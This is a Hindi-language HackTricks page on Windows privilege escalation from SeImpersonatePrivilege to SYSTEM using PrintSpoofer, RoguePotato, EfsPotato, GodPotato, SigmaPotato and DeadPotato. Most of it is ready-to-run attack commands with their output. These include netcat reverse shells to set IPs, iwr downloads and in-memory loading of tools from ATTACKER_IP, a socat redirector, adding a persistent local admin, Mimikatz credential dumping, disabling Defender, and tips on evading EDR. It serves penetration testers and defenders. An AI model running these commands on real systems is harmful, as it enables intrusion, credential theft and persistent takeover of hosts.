# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato, Windows Server 2019 और Windows 10 बिल्ड 1809 और उसके बाद के संस्करणों पर काम नहीं करता**। हालाँकि, [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) का इस्तेमाल **समान विशेषाधिकारों का लाभ उठाकर `NT AUTHORITY\SYSTEM`** स्तर की पहुँच पाने के लिए किया जा सकता है। यह [ब्लॉग पोस्ट](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) `PrintSpoofer` टूल के बारे में विस्तार से बताती है, जिसका इस्तेमाल Windows 10 और Server 2019 होस्ट पर प्रतिरूपण विशेषाधिकारों का दुरुपयोग करने के लिए किया जा सकता है, जहाँ JuicyPotato अब काम नहीं करता।<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> 2024–2025 में अक्सर अपडेट किया जाने वाला एक आधुनिक विकल्प SigmaPotato (GodPotato का फ़ोर्क) है, जो इन-मेमोरी/.NET रिफ़्लेक्शन उपयोग और विस्तृत OS समर्थन जोड़ता है। नीचे त्वरित उपयोग देखें और References में रिपॉज़िटरी देखें।

पृष्ठभूमि और मैन्युअल तकनीकों के लिए संबंधित पृष्ठ:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>आवश्यकताएँ और आम समस्याएँ

नीचे दी गई सभी तकनीकें ऐसे संदर्भ से प्रतिरूपण-सक्षम विशेषाधिकार प्राप्त सेवा का दुरुपयोग करने पर निर्भर करती हैं, जहाँ इन विशेषाधिकारों में से कोई एक मौजूद हो:

- SeImpersonatePrivilege (सबसे आम) या SeAssignPrimaryTokenPrivilege
- यदि टोकन में पहले से SeImpersonatePrivilege मौजूद है, तो High integrity आवश्यक नहीं है (यह कई सेवा खातों, जैसे IIS AppPool, MSSQL आदि के लिए सामान्य है)।

विशेषाधिकार तुरंत जाँचें:

```cmd
whoami /priv | findstr /i impersonate
```

संचालन संबंधी टिप्पणियाँ:

- यदि आपका शेल ऐसे प्रतिबंधित टोकन के तहत चलता है जिसमें SeImpersonatePrivilege नहीं है (कुछ संदर्भों में Local Service/Network Service के लिए यह आम है), तो FullPowers का उपयोग करके खाते के डिफ़ॉल्ट विशेषाधिकार वापस पाएँ, फिर Potato चलाएँ। उदाहरण: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- किसी प्रक्रिया के टोकन में उसी सेवा खाते या लॉगऑन सत्र के दूसरे टोकन की तुलना में कम विशेषाधिकार हो सकते हैं। कुछ कॉन्फ़िगरेशन में, उसी सत्र का नामित-पाइप क्लाइंट SeImpersonatePrivilege वाला अलग टोकन उपलब्ध करा सकता है, लेकिन सेवा की कॉन्फ़िगर की गई `RequiredPrivileges` और `whoami /priv` अलग-अलग चीज़ें बताते हैं और यह साबित नहीं करते कि ऐसा टोकन उपलब्ध है। प्रतिरूपण का रास्ता अपनाने पर विचार करने से पहले वास्तविक टोकन की पुष्टि करें।
- PrintSpoofer के लिए Print Spooler सेवा का चलना और स्थानीय RPC एंडपॉइंट (spoolss) के ज़रिए पहुँच योग्य होना आवश्यक है। ऐसे सुदृढ़ीकृत परिवेशों में जहाँ PrintNightmare के बाद Spooler अक्षम है, RoguePotato/GodPotato/DCOMPotato/EfsPotato को प्राथमिकता दें।
- RoguePotato के लिए TCP/135 पर पहुँच योग्य OXID रिज़ॉल्वर आवश्यक है। यदि आउटबाउंड ट्रैफ़िक अवरुद्ध है, तो रीडायरेक्टर/पोर्ट-फ़ॉरवर्डर का उपयोग करें (नीचे उदाहरण देखें)। इस्तेमाल किए जा रहे बिल्ड द्वारा समर्थित फ़्लैग जाँचें।
- EfsPotato/SharpEfsPotato, MS-EFSR का दुरुपयोग करते हैं; यदि कोई पाइप अवरुद्ध हो, तो वैकल्पिक पाइप (lsarpc, efsrpc, samr, lsass, netlogon) आज़माएँ।
- RpcBindingSetAuthInfo के दौरान त्रुटि 0x6d3 आम तौर पर अज्ञात/असमर्थित RPC प्रमाणीकरण सेवा का संकेत देती है; कोई दूसरा पाइप/ट्रांसपोर्ट आज़माएँ या सुनिश्चित करें कि लक्ष्य सेवा चल रही है।
- DeadPotato जैसे “सबकुछ-समेटने वाले” फ़ोर्क में अतिरिक्त पेलोड मॉड्यूल (Mimikatz/SharpHound/Defender off) शामिल होते हैं, जो डिस्क पर लिखते हैं; इनके स्लिम मूल संस्करणों की तुलना में EDR द्वारा पकड़े जाने की संभावना अधिक रहती है।

## <span class="translation-source-anchor" id="quick-demo"></span>त्वरित डेमो

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- मौजूदा कंसोल में इंटरैक्टिव प्रोसेस शुरू करने के लिए -i का उपयोग करें, या एक ही लाइन में कमांड चलाने के लिए -c का।
- Spooler सेवा आवश्यक है। यदि यह अक्षम है, तो यह विफल होगा।

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

[अपस्ट्रीम उपयोग](https://github.com/antonioCoco/RoguePotato#usage) में, `-e` कमांड देता है, `-l` स्थानीय रिज़ॉल्वर पोर्ट चुनता है, और वैकल्पिक `-c` CLSID चुनता है। यदि COM सक्रियण ऐसी सेवा शुरू करता है जिसका निष्पादन योग्य पथ पहले ही संशोधित किया जा चुका है, तो वह सेवा टोकन प्रतिरूपण से स्वतंत्र रूप से अपना बदला हुआ कमांड चला सकती है; देखे गए SYSTEM निष्पादन का श्रेय इस तकनीक को देने से पहले सेवा कॉन्फ़िगरेशन की जाँच करें।

यदि आउटबाउंड 135 अवरुद्ध है, तो अपने रीडायरेक्टर पर socat के ज़रिए OXID रिज़ॉल्वर को पिवट करें:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato, 2022 के अंत में जारी किया गया एक नया COM दुरुपयोग प्रिमिटिव है, जो Spooler/BITS के बजाय **PrintNotify** सेवा को निशाना बनाता है। बाइनरी PrintNotify COM सर्वर का इंस्टेंस बनाती है, नकली `IUnknown` को उसकी जगह रखती है, फिर `CreatePointerMoniker` के ज़रिए एक विशेषाधिकार-प्राप्त कॉलबैक ट्रिगर करती है। जब PrintNotify सेवा (**SYSTEM** के रूप में चल रही) वापस कनेक्ट करती है, तो प्रोसेस लौटाए गए टोकन की प्रतिलिपि बनाकर दिए गए पेलोड को पूर्ण विशेषाधिकारों के साथ शुरू करती है।<sup>[[13]](#references)</sup>

मुख्य परिचालन संबंधी बातें:

* यह Windows 10/11 और Windows Server 2012–2022 पर काम करता है, बशर्ते Print Workflow/PrintNotify सेवा इंस्टॉल हो (PrintNightmare के बाद पुरानी Spooler सेवा अक्षम होने पर भी यह मौजूद रहती है)।
* कॉलिंग कॉन्टेक्स्ट के पास **SeImpersonatePrivilege** होना आवश्यक है (IIS APPPOOL, MSSQL और शेड्यूल किए गए टास्क के सेवा खातों में आम तौर पर यह होता है)।
* यह सीधे कमांड या इंटरैक्टिव मोड—दोनों में काम करता है, ताकि आप मूल कंसोल के भीतर बने रह सकें। उदाहरण:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* चूँकि यह पूरी तरह COM-आधारित है, इसलिए नामित-पाइप लिसनर या बाहरी रीडायरेक्टर की आवश्यकता नहीं होती; इस वजह से उन होस्ट पर यह सीधे विकल्प के रूप में काम करता है जहाँ Defender, RoguePotato की RPC बाइंडिंग को रोकता है।

Ink Dragon जैसे ऑपरेटर, SharePoint पर ViewState RCE हासिल करने के तुरंत बाद PrintNotifyPotato चलाते हैं, ताकि ShadowPad इंस्टॉल करने से पहले `w3wp.exe` वर्कर से SYSTEM तक पिवट किया जा सके।<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

सुझाव: यदि एक पाइप विफल हो या EDR उसे रोक दे, तो अन्य समर्थित पाइप आज़माएँ:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- SeImpersonatePrivilege मौजूद होने पर यह Windows 8/8.1–11 और Server 2012–2022 पर काम करता है।
- इंस्टॉल किए गए रनटाइम से मेल खाने वाली बाइनरी लें (उदाहरण के लिए, आधुनिक Server 2022 पर `GodPotato-NET4.exe`)।
- यदि आपका शुरुआती निष्पादन माध्यम कम टाइमआउट वाला वेबशेल/UI है, तो पेलोड को स्क्रिप्ट के रूप में स्टेज करें और लंबे इनलाइन कमांड के बजाय GodPotato से उसे चलाने के लिए कहें।<sup>[[12]](#references)</sup>

लिखने योग्य IIS वेब रूट से तुरंत स्टेज करने का तरीका:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![छवि](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato में ऐसी सर्विस DCOM ऑब्जेक्ट्स को लक्षित करने वाले दो वैरिएंट हैं जिनका डिफ़ॉल्ट RPC_C_IMP_LEVEL_IMPERSONATE होता है। दिए गए बाइनरी बनाएँ या उनका उपयोग करें और अपना कमांड चलाएँ:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (अपडेट किया गया GodPotato फ़ोर्क)

SigmaPotato में आधुनिक सुविधाएँ हैं, जैसे .NET reflection के ज़रिए मेमोरी में निष्पादन और PowerShell रिवर्स शेल हेल्पर।<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

2024–2025 बिल्ड (v1.2.x) की अतिरिक्त सुविधाएँ:
- अंतर्निहित रिवर्स शेल फ़्लैग `--revshell` और PowerShell की 1024-अक्षर सीमा हटाई गई है, ताकि आप लंबे AMSI-बायपासिंग पेलोड एक ही बार में चला सकें।
- Reflection-अनुकूल सिंटैक्स (`[SigmaPotato]::Main()`), साथ ही सामान्य heuristics को भ्रमित करने के लिए `VirtualAllocExNuma()` के ज़रिए एक प्रारंभिक AV-बचाव तरकीब।
- PowerShell Core परिवेशों के लिए .NET 2.0 के विरुद्ध संकलित अलग `SigmaPotatoCore.exe`।

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (मॉड्यूल वाला 2024 का GodPotato पुनर्कार्य)

DeadPotato, GodPotato की OXID/DCOM प्रतिरूपण शृंखला को बनाए रखता है, लेकिन इसमें पोस्ट-एक्सप्लॉइटेशन हेल्पर शामिल हैं, ताकि ऑपरेटर तुरंत SYSTEM अधिकार प्राप्त कर सकें और अतिरिक्त टूलिंग के बिना persistence/collection कर सकें।<sup>[[15]](#references)</sup>

आम मॉड्यूल (सभी के लिए SeImpersonatePrivilege आवश्यक है):

- `-cmd "<cmd>"` — SYSTEM के रूप में कोई भी कमांड चलाएँ।
- `-rev <ip:port>` — तुरंत रिवर्स शेल।
- `-newadmin user:pass` — persistence के लिए स्थानीय admin बनाएँ।
- `-mimi sam|lsa|all` — credentials डंप करने के लिए Mimikatz को डिस्क पर रखें और चलाएँ (डिस्क को छूता है, आसानी से पकड़ में आता है)।
- `-sharphound` — SYSTEM के रूप में SharpHound collection चलाएँ।
- `-defender off` — Defender का रीयल-टाइम सुरक्षा बंद करें (बहुत आसानी से पकड़ में आता है)।

उदाहरण के लिए एक-लाइन कमांड:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

चूँकि इसमें अतिरिक्त बाइनरी शामिल हैं, इसलिए AV/EDR से ज़्यादा फ़्लैग मिलने की अपेक्षा करें; जहाँ छिपकर काम करना महत्वपूर्ण हो, वहाँ हल्के GodPotato/SigmaPotato का उपयोग करें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [PrintSpoofer – Windows 10 और Server 2019 पर प्रतिरूपण विशेषाधिकारों का दुरुपयोग](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [अब और JuicyPotato नहीं? पुरानी कहानी, RoguePotato का स्वागत है](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – सेवा खातों के लिए डिफ़ॉल्ट टोकन विशेषाधिकार बहाल करें](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — WMP NTLM लीक → वेबरूट तक NTFS जंक्शन RCE → SYSTEM तक FullPowers + GodPotato](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — LibreOffice मैक्रो → IIS वेबशेल → SYSTEM तक GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Ink Dragon के भीतर: गुप्त आक्रामक अभियान के रिले नेटवर्क और आंतरिक कार्यप्रणाली का खुलासा](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – अंतर्निहित post-ex मॉड्यूल के साथ GodPotato का पुनर्लेखन](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
